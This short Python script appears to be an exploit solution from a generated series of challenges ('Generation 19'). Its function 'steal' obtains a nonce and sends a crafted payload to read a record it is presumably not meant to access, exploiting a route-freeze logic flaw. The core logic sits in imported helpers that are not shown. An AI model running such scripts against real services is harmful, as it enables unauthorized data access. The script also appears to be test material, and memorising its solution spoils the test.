#!/usr/bin/env python3
"""Generation 19: first-discovery route freeze hides a cheaper uplink."""
import sys
from exploits.g19 import nonce, read


def steal(base_url: str, record_id: str) -> str:
    n = nonce(base_url, record_id)
    return read(base_url, record_id, {"role": "route-freeze", "tag": n % 967,
        "route_edges": [5, 1, 1, 50]})


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
